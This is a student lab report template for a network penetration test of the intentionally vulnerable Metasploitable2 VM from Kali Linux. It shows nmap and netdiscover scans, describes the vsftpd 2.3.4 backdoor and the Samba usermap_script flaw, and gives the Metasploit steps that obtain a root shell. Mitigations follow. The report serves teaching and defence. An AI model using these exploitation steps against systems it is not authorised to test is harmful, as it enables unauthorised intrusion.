# Network Penetration Testing (NPT) using Kali Linux and Metasploitable2

## 1. Title Page
**Project Title:** Network Penetration Testing (NPT) using Kali Linux and Metasploitable2
**Student Name:** [Your Name]
**Roll Number / ID:** [Your Roll Number]
**Course / Instructor Name:** [Course Name / Instructor Name]
**Submission Date:** [Date]

---

## 2. Introduction
**Purpose of Penetration Testing:**
The purpose of this penetration test is to simulate a real-world cyber attack on a target system to identify, exploit, and document security vulnerabilities. This proactive approach helps organizations understand their security posture and apply necessary remediations before malicious actors can exploit them.

**Scope of this project:**
The scope of this engagement is strictly limited to the local testing environment. 
* **Attacker System:** Kali Linux 
* **Target System:** Metasploitable2 (an intentionally vulnerable Linux virtual machine)
* **Network Mode:** Local NAT / Host-Only Network

---

## 3. Methodology
**Step-by-step approach:**
1. **Reconnaissance & Discovery:** Identifying the target's IP address on the local network.
2. **Scanning & Enumeration:** Discovering open ports, running services, and specific software versions.
3. **Vulnerability Analysis:** Cross-referencing discovered services with public vulnerability databases (CVEs).
4. **Exploitation:** Utilizing tools to exploit identified vulnerabilities and gain unauthorized access (shell access).
5. **Reporting & Mitigation:** Documenting the findings and proposing security controls to remediate the flaws.

**Tools Used:**
* `netdiscover` / `arp-scan` (Network Discovery)
* `nmap` (Port Scanning and Service Enumeration)
* `searchsploit` (Vulnerability Searching)
* `Metasploit Framework` / `msfconsole` (Exploitation)

---

## 4. Findings
### 4.1 Discovering the Target Host
To identify the IP address of the Metasploitable2 machine on the network, an ARP scan was performed.

**Command Used:**
```bash
sudo netdiscover -r 192.168.x.0/24  # (Replace with your actual subnet)
```
*Target IP Identified:* `192.168.x.x` (Replace with the IP found)

> **[INSERT SCREENSHOT 1: Output of netdiscover showing the target IP]**

### 4.2 Scanning for Open Ports and Services
A comprehensive Nmap scan was conducted to identify open ports, service versions, and default scripts.

**Command Used:**
```bash
nmap -sC -sV -p- <Target_IP>
```

**Key Discovered Services:**
* **Port 21 / TCP:** FTP (vsftpd 2.3.4)
* **Port 22 / TCP:** SSH (OpenSSH 4.7p1 Debian)
* **Port 23 / TCP:** Telnet (Linux telnetd)
* **Port 139/445 / TCP:** Samba smbd 3.X (Samba 3.0.20-Debian)

> **[INSERT SCREENSHOT 2: Output of Nmap scan showing open ports]**

### 4.3 Vulnerability Identification
Based on the Nmap results, the following critical vulnerabilities were identified:

#### Vulnerability 1: vsftpd 2.3.4 Backdoor
* **CVE ID:** CVE-2011-2523
* **CVSS Score:** 10.0 (Critical)
* **Description:** vsftpd version 2.3.4 contains a malicious backdoor that was introduced into the source code archive. If a username ending in a smiley face `:)` is entered, the service opens a listening shell on port 6200.
* **Impact:** Allows a remote, unauthenticated attacker to execute arbitrary commands as the `root` user, leading to a complete system compromise.
* **Possible Exploits:** Metasploit `exploit/unix/ftp/vsftpd_234_backdoor`

#### Vulnerability 2: Samba "usermap_script" Command Execution
* **CVE ID:** CVE-2007-2447
* **CVSS Score:** 6.0 (Medium / High)
* **Description:** Samba 3.0.20 through 3.0.25rc3 allows remote attackers to execute arbitrary commands by specifying a malicious username containing shell metacharacters when the `username map script` configuration option is enabled.
* **Impact:** Allows remote command execution with `root` privileges.
* **Possible Exploits:** Metasploit `exploit/multi/samba/usermap_script`

---

## 5. Exploitation
For this engagement, the **vsftpd 2.3.4 Backdoor** was actively exploited using the Metasploit Framework to gain root access to the target.

**Exploitation Steps:**
1. Launch Metasploit Framework:
   ```bash
   msfconsole
   ```
2. Select the exploit module:
   ```bash
   use exploit/unix/ftp/vsftpd_234_backdoor
   ```
3. Set the target IP address:
   ```bash
   set RHOSTS <Target_IP>
   ```
4. Execute the exploit:
   ```bash
   exploit
   ```

> **[INSERT SCREENSHOT 3: Commands typed in msfconsole to configure the exploit]**

**Proof of Concept (PoC):**
The exploit successfully executed, bypassing authentication and providing a command shell with `root` privileges.

**Verification Commands Executed:**
```bash
whoami    # Output: root
hostname  # Output: metasploitable
uname -a  # Output: Linux metasploitable 2.6.24-16-server...
```

> **[INSERT SCREENSHOT 4: Successful shell access showing 'whoami' returning 'root']**

---

## 6. Mitigation / Prevention
To secure the system against the exploited vulnerabilities, the following mitigations must be applied:

**1. Mitigation for vsftpd 2.3.4 (FTP):**
* **Security Control:** Patching and Updating.
* **Action:** The backdoor is specific to version 2.3.4. Immediately update the FTP server to a secure, patched version (e.g., vsftpd 3.x). Alternatively, if FTP is not strictly required, disable the service entirely and rely on secure file transfer protocols like SFTP or SCP.
* **Configuration Hardening:** Disable anonymous FTP logins.

**2. Mitigation for Samba 3.0.20:**
* **Security Control:** Patch Management.
* **Action:** Upgrade Samba to the latest stable release that patches CVE-2007-2447. 
* **Configuration Hardening:** Ensure the `username map script` directive is removed or securely configured in `smb.conf` if not actively needed.

**3. General Defense Strategies:**
* **Network Segmentation:** Isolate critical servers from the rest of the network using VLANs and firewalls.
* **Firewall Rules:** Implement an iptables or hardware firewall rule to drop traffic on port 6200 (the backdoor port) and restrict port 21/445 access to trusted IP addresses only.

---

## 7. Conclusion
**Summary of the Penetration Test:**
The penetration test against the Metasploitable2 machine successfully identified multiple critical vulnerabilities due to outdated and misconfigured services. By exploiting the vsftpd 2.3.4 backdoor, complete administrative (`root`) control over the system was achieved without requiring legitimate credentials. 

**Lessons Learned:**
This exercise highlights the critical importance of regular vulnerability scanning and patch management. Running outdated software with known exploits presents a trivial entry point for attackers. Disabling unused services and applying defense-in-depth principles (like firewalls) are essential for maintaining network security.

---

## 8. References
1. **NVD - CVE-2011-2523:** https://nvd.nist.gov/vuln/detail/CVE-2011-2523
2. **NVD - CVE-2007-2447:** https://nvd.nist.gov/vuln/detail/CVE-2007-2447
3. **Rapid7 vsftpd_234_backdoor Module:** https://www.rapid7.com/db/modules/exploit/unix/ftp/vsftpd_234_backdoor/
4. **Metasploit Framework:** https://www.metasploit.com/
5. **Nmap Network Scanner:** https://nmap.org/
